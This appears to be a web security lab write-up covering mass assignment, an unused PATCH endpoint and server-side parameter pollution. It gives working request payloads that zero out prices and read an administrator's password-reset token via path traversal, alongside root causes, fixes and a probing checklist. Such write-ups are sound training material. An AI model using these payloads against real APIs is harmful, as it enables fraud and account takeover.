# API Testing — Three Labs, One Question

An API is the application's real contract. The UI is a client of it — one client among many, and the least interesting one. Every API testing finding in this write-up comes from the same question:

> **What does the API accept, as opposed to what the UI sends?**

The UI sends one shape of request. The API accepts a superset. Everything in that gap is testable.

Three labs: two Practitioner, one Expert.

---

## 1. The three gaps

| Gap | Question | Lab |
|---|---|---|
| **Unused fields** | does the server bind JSON keys the UI never sends? | mass assignment |
| **Unused methods** | does the endpoint accept a verb the UI never uses? | unused API endpoint |
| **Unused URL structure** | where does my input land inside the server's own request? | server-side parameter pollution |

All three are documentation problems, not code problems: the API does more than the client needs, and the extra surface is untested.

---

## 2. Lab — Mass assignment (Practitioner)

### Observation

`GET /api/checkout` returns the object the client is expected to send back:

```json
{
  "chosen_discount": { "percentage": 0 },
  "chosen_products": [
    { "product_id": "1", "name": "Lightweight \"l33t\" Leather Jacket",
      "quantity": 1, "item_price": 133700 }
  ]
}
```

`chosen_discount` appears nowhere in the UI. The store credit is $100, the jacket is $1337.00.

### Exploit

`POST /api/checkout` with the same body and one value changed:

```json
{"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}
```

### Proof

```
HTTP/2 201 Created
Location: /cart/order-confirmation?order-confirmed=true
```

Store credit: `$0.00`. Order total: `$0.00`. The jacket is in the cart, unpaid for.

### Root cause

The framework binds the request body directly onto the order object. Any key present in the model can be set by the client; the UI merely never offers it. `chosen_discount` is a legitimate field, so no validation rejects it — and no code checks that the *client* is allowed to choose it.

### Fix

- Bind to an explicit allow-list (DTO / strong parameters), never to the model.
- Discounts are computed server-side from a rule engine; the client sends a coupon identifier at most.
- Recompute the total server-side at order creation and reject any mismatch with the client's view.

---

## 3. Lab — Unused API endpoint (Practitioner)

### Observation

The product page fetches its price from:

```http
GET /api/products/1/price HTTP/2
→ 200 {"price":"$1337.00","message":"11 people are watching this item right now"}
```

The UI only ever reads. A `GET` with a body is ignored, so the body alone changes nothing — the **verb** is the variable.

### Exploit

Change the method to `PATCH` and send a body:

```http
PATCH /api/products/1/price HTTP/2
Content-Type: application/json

{"price":0}
```

Sequence actually observed, and what each step taught:

| Request | Response | Meaning |
|---|---|---|
| `PATCH` as an anonymous session | `401 Unauthorized` | the endpoint requires auth — it exists |
| `PATCH` after logging in as `wiener` | `200 {"price":"$0.00"}` | accepted |
| reload the product page | price is `$0.00` | the change is **global**, not per-session |

### Proof

```
Order confirmation — Total: $0.00 — Store credit: $0.00
```

### Root cause

A write method exists on a resource the client only reads. Authentication is enforced; **authorisation is not** — any authenticated user may rewrite the catalogue.

### Fix

- Remove unused verbs. If the endpoint has no write use case, it does not need a write handler.
- If it does, require an elevated role and log the change with the actor.
- Prices belong to the catalogue service, not to a public API resource.

> **`401` vs `403`.** `401` means *I don't know who you are* — log in and retry. `403` means *I know you, and no*. Only the second one is a finding. Both are information; neither is a dead end.

---

## 4. Lab — Server-side parameter pollution in a REST URL (Expert)

**Goal:** log in as `administrator` and delete `carlos`.

### Observation

The password reset form sends one parameter:

```http
POST /forgot-password HTTP/2
Content-Type: application/x-www-form-urlencoded

csrf=…&username=administrator
→ {"type":"email","result":"*****@normal-user.net"}
```

The response is not the application's output — it is the **internal API's** output. The application has placed the `username` value into the path of its own request:

```
/api/internal/v1/users/<username>/field/email
```

So the input controls **part of a URL path**, not just a value.

### Mapping the control

| Payload | Response | What it proves |
|---|---|---|
| `administrator%23` | `Invalid route. Please refer to the API definition` | `#` truncates the trailing path — the input is in the path |
| `administrator%3F` | `Invalid route` | `?` starts a query and truncates the path |
| `./administrator` | the original response | `./` stays on the same path |
| `../administrator` | `Invalid route` | `../` reaches a different path |
| `../../../../%23` | `500` + upstream HTML `404 Not Found` | we are **outside** the API root |

That last message is the important one: `Invalid route` means *inside the API, wrong route*; the upstream `404` means *outside it*. And the response echoing the upstream body means we have a **read channel**.

### Reading the API definition

```
username=../../../../openapi.json%23
```

```json
"openapi":"3.0.0",
"info":{"title":"User API","version":"2.0.0"},
"paths":{"…/users/{username}/field/{field}":{…}}
```

Two parameters: `username` and **`field`**. The application only ever asks for `email`.

### Walking the field parameter

| Payload | Response |
|---|---|
| `administrator/field/foo%23` | `This version of API only supports the email field for security reasons` |
| `administrator/field/email%23` | the original response — valid field |
| `administrator/field/passwordResetToken%23` | `This version of API only supports the email field…` |

The phrase **"this version"** is the hint: the restriction lives in one version of the API, and the version is part of the URL we control.

### Exploit

```
username=../../v1/users/administrator/field/passwordResetToken%23
```

```json
{"type":"passwordResetToken","result":"lazqbrtfn2utbggnjenltozdpgbh0sam"}
```

Then the reset flow the JavaScript already knows:

```
/forgot-password?passwordResetToken=lazqbrtfn2utbggnjenltozdpgbh0sam
```

Set a new password, log in as `administrator`, delete `carlos`.

### Root cause

Three weaknesses stacked:

1. **Unescaped interpolation into a URL path.** The username is concatenated into an internal URL without encoding.
2. **An API that returns any declared field on demand.** `field` is a parameter, and the client is trusted to choose it.
3. **Upstream error messages returned to the user.** *"Invalid route. Please refer to the API definition"* is a map handed to the attacker.

The version negotiation is the final link: the newest version blocks `passwordResetToken`, but the older one still serves it, and `../` selects it.

### Fix

- Pass the username as a **parameter**, never as path segment; encode it.
- Allow-list the `field` parameter server-side per version, and refuse anything the caller is not entitled to.
- Retire old API versions at the gateway, not in application code.
- Return a generic error; log the upstream detail internally.

---

## 5. Findings table

| # | Lab | Class | Impact | Severity |
|---|---|---|---|---|
| 1 | Mass assignment | API — excessive data binding | order at an arbitrary price | High |
| 2 | Unused endpoint | API — undocumented write verb / missing authz | global price manipulation | High |
| 3 | SPP in REST URL (Expert) | API — path injection + field disclosure | full account takeover of `administrator` | Critical |

---

## 6. Testing checklist

- [ ] Capture every `GET` the UI makes to `/api/…` — the response shape tells you what you may send back.
- [ ] Send that shape back with `POST` / `PUT` / `PATCH`, adding one key the UI never sends (`price`, `discount`, `role`, `verified`, `owner_id`).
- [ ] Try every method on every endpoint: `OPTIONS`, `GET`, `POST`, `PATCH`, `PUT`, `DELETE`. `401` then `403` distinguishes "needs auth" from "forbidden".
- [ ] Look for undocumented verbs on read-only resources.
- [ ] Any input that ends up in a URL server-side: try `#`, `?`, `/`, `../`, `%00`.
- [ ] Request `openapi.json`, `swagger.json`, `api-docs` at the API root and one level above it.
- [ ] When an error says *"this version"*, look for the other versions in the path.
- [ ] Ask of every field: **who is allowed to set this?**

---

## 7. Lessons

1. **The UI is one client of the API, and the least trusted one.** Everything the test showed came from asking what else the API accepts.
2. **A `GET` with a body does nothing.** The verb, not the payload, decides what the server does with it. Three requests were wasted before the method changed.
3. **`401` is not a wall, it is a door.** Authenticate and retry — the finding appears after login far more often than before it.
4. **Errors are reconnaissance.** `Invalid route. Please refer to the API definition` pointed straight at `openapi.json`, which gave the entire endpoint schema.
5. **`Invalid route` vs upstream `404`** is how you know whether you are inside or outside the API — the same "which component answered me" discipline as the SSRF labs.
6. **`./` and `../` are a ruler.** One stays, one moves; that difference is the proof that your input is in the path.
7. **"For security reasons, this version only supports…"** is not a defence — it is an invitation to find the other version.
8. **A token read from an API is a session.** The chain ended in full administrator takeover, but every link was a normal HTTP request with no exploit code.
